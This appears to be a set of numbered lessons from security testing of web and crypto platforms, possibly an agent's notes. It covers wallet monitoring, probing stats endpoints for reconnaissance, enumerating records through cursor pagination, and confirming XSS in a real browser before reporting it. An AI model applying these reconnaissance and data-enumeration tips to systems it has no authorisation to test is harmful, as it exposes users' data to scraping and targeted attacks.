38. **Dev wallet monitoring on EVM chains** — to monitor a dev for new token deployments, poll Blockscout API: `GET /api/v2/addresses/{dev}/transactions?order=desc`. Check for contract creation transactions (to==null or created_contract field). Use systemd service for persistence. See `scripts/evm-dev-monitor.py` for reference implementation with multi-wallet support, Telegram alerts, and automatic initial deployment loading.
31. **Platform stats endpoints are reconnaissance gold** — `/api/platform/stats` leaked user count (16,920), TVL (5.22 ETH), daily/monthly volume, and launchpad metrics. These enable targeted attacks and valuation assessment. Always probe stats/counts endpoints early.
32. **Cursor-based pagination enables full DB dump** — leaderboard, trades, and feed endpoints all use cursor pagination. Test: fetch page 1, extract nextCursor, fetch page 2, repeat. Count unique entries across 5+ pages to estimate total database size.
29. **sell price = 0 at supply = 0 is CORRECT, not a bug** — in bonding curve contracts (friend.tv style), when no keys exist for a subject, you can't sell what doesn't exist. The sell price should become positive once supply > 0. Don't report this as "first buyer funds trapped" without verifying sell price at supply=1+.
53. **Stored payload ≠ stored XSS** — Cancore appName payload was stored raw by the API (zero server sanitization) yet React rendered it as escaped text; alert() never fired in a real Playwright session. Server-side non-sanitization alone = Low hygiene finding. A browser-executed alert is the only acceptable proof for an XSS claim. This exact claim was retracted after browser verification — submitting it would have drawn "not exploitable, React escapes it" and damaged the whole report's credibility.
54. **Playwright SPA login flows** — marketing `/login` often redirects to the landing page; the real chain is usually gate-button → `/auth` → `/signin` → provider option → legacy form. `page.evaluate(fetch(...))` from `about:blank` hits CORS — do UI login and poll `localStorage` for token keys after submit. Sensitive pages often sit behind a login GATE — click through it. Order of operations: login FIRST, create fresh payload SECOND (mind expiry windows), then visit the render page.
